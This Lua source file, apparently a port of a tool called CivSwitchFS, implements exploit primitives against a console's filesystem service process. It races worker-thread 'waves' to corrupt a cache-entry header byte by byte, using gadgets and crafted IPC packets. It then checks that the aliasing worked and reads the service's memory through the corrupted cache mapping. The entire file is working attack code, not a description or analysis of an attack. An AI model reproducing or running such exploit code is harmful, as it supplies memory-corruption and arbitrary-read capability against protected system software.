-- fs_cache.lua — port of CivSwitchFS src/core/helpers/cache.mjs
-- (installAddressHeader, qualifyCacheBucketPeriod, inspectCandidateCacheAlias)
-- plus readFsAddressBytes from helpers/util.mjs (the cache-mapped memory read).
local mem = require("bl.fs_mem")
local ipc = require("bl.fs_ipc")
local wave = require("bl.fs_wave")
local analyze = require("bl.fs_analyze")
local threads = require("bl.fs_threads")
local reservation = require("bl.fs_reservation")

local M = {}

-- readFsAddressBytes (util.mjs:22-115): read `length` bytes of FS-process
-- memory at `address` through the installed cache mapping. Reads whole cache
-- chunks; returns a byte array.
function M.readFsAddressBytes(S, input)
    local config = input.config
    local addressPlan = input.addressPlan
    local address, length = input.address, input.length
    local outputBuf = input.outputBuf
    local allowedWindow = input.allowedWindow
    local allowedStart = allowedWindow and allowedWindow.start or
        addressPlan.lowerWindow.proposedStart
    local allowedEnd = allowedWindow and allowedWindow.end_ or
        (addressPlan.target + config.CONTROL_SIZE)
    if address < allowedStart or address + length > allowedEnd then
        return { ok = false, error = "address is outside its explicit bounded window" }
    end

    local bytes = {}
    local currentAddress, remaining = address, length
    while remaining > 0 do
        local fileOffset = currentAddress - addressPlan.addressBias
        local bucketIndex = math.floor(fileOffset / config.CONTROL_SIZE) *
            config.CONTROL_SIZE % config.ROOT_CAPTURE_CHUNK
        local requestOffset, prefix
        if bucketIndex == 0 then
            requestOffset = fileOffset
            prefix = 0
        else
            requestOffset = math.floor(fileOffset / config.ROOT_CAPTURE_CHUNK) *
                config.ROOT_CAPTURE_CHUNK
            prefix = fileOffset - requestOffset
        end
        local take = math.min(remaining,
            config.ROOT_CAPTURE_CHUNK - (bucketIndex == 0 and 0 or prefix))
        local requestSize = (bucketIndex == 0 and 0 or prefix) + take
        if requestOffset < 0 or requestSize <= 0 or
           requestOffset + requestSize > addressPlan.storageSize then
            return { ok = false,
                     error = "aligned read is outside its explicit bounded window" }
        end
        mem.fill(outputBuf, 0xA5, requestSize)
        local reply = ipc.ipcStorageRead(S, input.candidateHandle,
                                         requestOffset, requestSize, outputBuf)
        if reply.error ~= 0 then
            return { ok = false, fatal = true,
                error = ("IStorage::Read=%s transport=%s offset=0x%x size=0x%x")
                    :format(mem.hex32(reply.error),
                            mem.hex32(reply.transport or 0),
                            requestOffset, requestSize) }
        end
        if not mem.hasByteDifferent(outputBuf + prefix, take, 0xA5) then
            return { ok = false, fatal = true, error = "read window remained poison" }
        end
        local p = (bucketIndex == 0 and 0 or prefix)
        for i = 0, take - 1 do
            bytes[#bytes + 1] = mem.rd8(outputBuf + p + i)
        end
        currentAddress = currentAddress + take
        remaining = remaining - take
    end
    return { ok = true, bytes = bytes, buffer = outputBuf, bufferOffset = 0 }
end

-- installAddressHeader (cache.mjs:31-205): race-copy a cache-entry header.
function M.installAddressHeader(S, input)
    local config = input.config
    local desiredBytes = input.desiredBytes
    local stageName = input.stageName or "cache-address"
    local previous = input.addressCopy or input
    local copyWavesTotal = previous.copyWavesTotal or 0
    local wavesJoined = previous.wavesJoined or 0
    local wavesStarted = previous.wavesStarted or 0
    local workerStateSafe = previous.workerStateSafe ~= false
    local candidateCacheNeedsRetirement =
        previous.candidateCacheNeedsRetirement
    local shouldStop = input.shouldStop
    local gadgets = input.G or previous.G
    local pinHandle = previous.pinHandle
    local pinFirstWaveQualified = previous.pinFirstWaveQualified
    if input.pinHandle ~= nil then pinHandle = input.pinHandle end
    if input.pinFirstWaveQualified ~= nil then
        pinFirstWaveQualified = input.pinFirstWaveQualified
    end
    input.pinHandle = pinHandle
    input.pinFirstWaveQualified = pinFirstWaveQualified

    local function copyResult(ok)
        -- Carry the complete read/write/cleanup context across each header
        -- copy. A counters-only table loses REQ, dirty buffers, handles and
        -- the baselines later promotion and retirement must inspect.
        local state = {}
        for k, v in pairs(input) do
            if k ~= "addressCopy" then state[k] = v end
        end
        for k, v in pairs(input.addressCopy or {}) do state[k] = v end
        state.candidateCacheNeedsRetirement = candidateCacheNeedsRetirement
        state.copyWavesTotal = copyWavesTotal
        state.wavesJoined = wavesJoined
        state.wavesStarted = wavesStarted
        state.workerStateSafe = workerStateSafe
        state.pinHandle = pinHandle
        state.pinFirstWaveQualified = pinFirstWaveQualified
        return { ok = ok, addressCopy = state }
    end

    local padded = {}
    if not gadgets then return copyResult(false) end
    for i = 1, #desiredBytes do padded[i] = desiredBytes[i] end
    if #padded == 0 or padded[#padded] ~= 0 then padded[#padded + 1] = 0 end
    local oksteps, err = pcall(wave.nulWrites, padded)
    if not oksteps then return copyResult(false) end
    local steps = err
    if #steps == 0 then return copyResult(false) end
    if shouldStop and shouldStop() then return copyResult(false) end

    for stepIdx = 1, #steps do
        local step = steps[stepIdx]
        local confirmed = false
        local addrAttempts, addrWinFail, addrPreLow, addrPathMiss = 0, 0, 0, 0
        for attempt = 1, config.MAX_CACHE_WAVES_PER_STEP do
            if shouldStop and shouldStop() then break end
            addrAttempts = addrAttempts + 1
            if not ipc.writeDirtyData(S, input.savedHandle,
                    input.dirtyFilePath, config.DIRTY_FILE_SIZE,
                    input.dirtyWriteBuf, input.dirtyWritePkt) then
                return copyResult(false)
            end
            wave.resetWaveState(S, input.waveData, input.REQ, input.gates,
                                input.waveExtra)
            local payloadSetup = wave.configurePayload(step.bytes, {
                config = config, REQ = input.REQ,
                fragmentBufs = input.fragmentBufs,
                triggerBuf = input.triggerBuf })
            if not payloadSetup.configured then return copyResult(false) end
            local group = reservation.openReservationGroup(S,
                input.rootSession, input.pktBuf, 59)
            if not group.ok then return copyResult(false) end

            ipc.prepPacket(input.REQ[10], 4, 8, {})
            mem.wr8(input.REQ[10] + 0x10, 2)
            mem.wr32(input.REQ[10] + 0x14, group.outer)
            mem.wr32(input.REQ[10] + 0x1C, 0)
            mem.wr64(threads.frameArgSlot(input.waveData.frames[10],
                input.sendIndices[10], 0), group.session)
            mem.wr64(threads.frameArgSlot(input.waveData.frames[13],
                input.sendIndices[13], 0), input.triggerHandle)
            mem.wr32(input.pinPkt + 0x18, 1009)

            local w = wave.executeWave(S, input.waveData.frames,
                input.rawScheduling, input.workerResources, input.gates,
                input.sendIndices, config.workerRoles, gadgets)
            if w.started == config.WORKER_COUNT then
                wavesStarted = wavesStarted + 1
            end
            if w.created < config.WORKER_COUNT or w.pinned < config.WORKER_COUNT
               or w.started < config.WORKER_COUNT then
                workerStateSafe = w.workerStateSafe == true
                if workerStateSafe then
                    local releaseCode = threads.roleSendCode(
                        input.waveData.frames, 10, input.sendIndices[10])
                    reservation.closeReservationGroup(S, group,
                        w.created < config.WORKER_COUNT or releaseCode ~= 0,
                        input.pktBuf)
                else
                    input.unsafeReservationGroup = group
                end
                return copyResult(false)
            end
            if w.joined < config.WORKER_COUNT then
                workerStateSafe = false
                input.unsafeReservationGroup = group
                return copyResult(false)
            end
            wavesJoined = wavesJoined + 1

            local result = analyze.analyzeWave(S, stageName,
                { done = w.done, joined = w.joined, signalResult = w.signalResult },
                group, false, input)
            if result.pinHandle ~= nil then pinHandle = result.pinHandle end
            if result.pinFirstWaveQualified ~= nil then
                pinFirstWaveQualified = result.pinFirstWaveQualified
            end
            input.pinHandle = pinHandle
            input.pinFirstWaveQualified = pinFirstWaveQualified
            input.analysis.pinHandle = result.pinHandle
            input.analysis.pinFirstWaveQualified = result.pinFirstWaveQualified
            local releaseWasSent = threads.roleSendCode(input.waveData.frames,
                10, input.sendIndices[10]) == 0
            reservation.closeReservationGroup(S, group, not releaseWasSent,
                                              input.pktBuf)
            copyWavesTotal = copyWavesTotal + 1

            local accepted = result.window and result.preReleaseUsed ~= nil and
                result.preReleaseUsed >= config.FIELD_MINIMUM_CACHE_HELD and
                #result.changedPaths == 0
            if not accepted then
                if not result.window then addrWinFail = addrWinFail + 1
                elseif result.preReleaseUsed == nil or
                       result.preReleaseUsed < config.FIELD_MINIMUM_CACHE_HELD then
                    addrPreLow = addrPreLow + 1
                else addrPathMiss = addrPathMiss + 1 end
            else
                candidateCacheNeedsRetirement = true
                confirmed = true
            end
            if confirmed then break end
        end
        if not confirmed then return copyResult(false) end
    end
    if shouldStop and shouldStop() then return copyResult(false) end
    return copyResult(true)
end

-- qualifyCacheBucketPeriod (cache.mjs:206-247).
local function merged(base, extra)
    local out = {}
    for k, v in pairs(base) do out[k] = v end
    for k, v in pairs(extra) do out[k] = v end
    return out
end

function M.qualifyCacheBucketPeriod(S, input)
    local controlBuf = mem.allocPage(0x1000)
    mem.fill(controlBuf, 0xA5, 16)
    local control = ipc.ipcStorageRead(S, input.storageHandle, 0x28000, 16,
                                       controlBuf)
    if control.error ~= 0 then
        return { ok = false, addressCopy = input.addressCopy }
    end
    local prefixCopy = M.installAddressHeader(S, merged(input, {
        desiredBytes = { 0xC2, 0x80, 0x02 },
        stageName = "cache-period-prefix",
        shouldStop = input.shouldStop }))
    local addressCopy = prefixCopy.addressCopy
    local periodPrefixOk = prefixCopy.ok
    local periodZeroOk = false
    if periodPrefixOk then
        local zeroCopy = M.installAddressHeader(S, merged(input, {
            addressCopy = addressCopy,
            desiredBytes = {}, stageName = "cache-period-zero",
            shouldStop = input.shouldStop }))
        addressCopy = zeroCopy.addressCopy
        periodZeroOk = zeroCopy.ok
    end
    local periodAliasOk = false
    if periodZeroOk then
        local periodBuf = mem.allocPage(0x1000)
        mem.fill(periodBuf, 0xA5, 16)
        local periodRead = ipc.ipcStorageRead(S, input.candidateHandle,
                                              0x28000, 16, periodBuf)
        local periodHex = periodRead.error == 0 and
            mem.readHexBytes(periodBuf, 16) or ""
        periodAliasOk = periodRead.error == 0 and periodHex == input.primeHex
    end
    return { ok = periodAliasOk, addressCopy = addressCopy }
end

-- inspectCandidateCacheAlias (cache.mjs:249-276).
function M.inspectCandidateCacheAlias(S, candidateHandle, addressCopy)
    if not addressCopy or not addressCopy.config then
        return { state = "unavailable", error = nil,
                 detail = "address baseline unavailable" }
    end
    local baseline = addressCopy.aliasControlHex
    local aliasBytes = addressCopy.primeHex
    if not baseline or not aliasBytes or baseline == aliasBytes then
        return { state = "unavailable", error = nil,
                 detail = "distinct baseline missing" }
    end
    local verifyBuf = mem.allocPage(0x1000)
    mem.fill(verifyBuf, 0xA5, 16)
    local readback = ipc.ipcStorageRead(S, candidateHandle,
        addressCopy.config.ALIAS_OFFSET, 16, verifyBuf)
    if readback.error ~= 0 then
        return { state = "unavailable", error = readback.error,
                 detail = "candidate alias read failed" }
    end
    local readbackHex = mem.readHexBytes(verifyBuf, 16)
    if readbackHex == baseline then
        return { state = "original", error = 0, readbackHex = readbackHex }
    end
    if readbackHex == aliasBytes then
        return { state = "aliased", error = 0, readbackHex = readbackHex }
    end
    return { state = "unexpected", error = 0, readbackHex = readbackHex }
end

return M
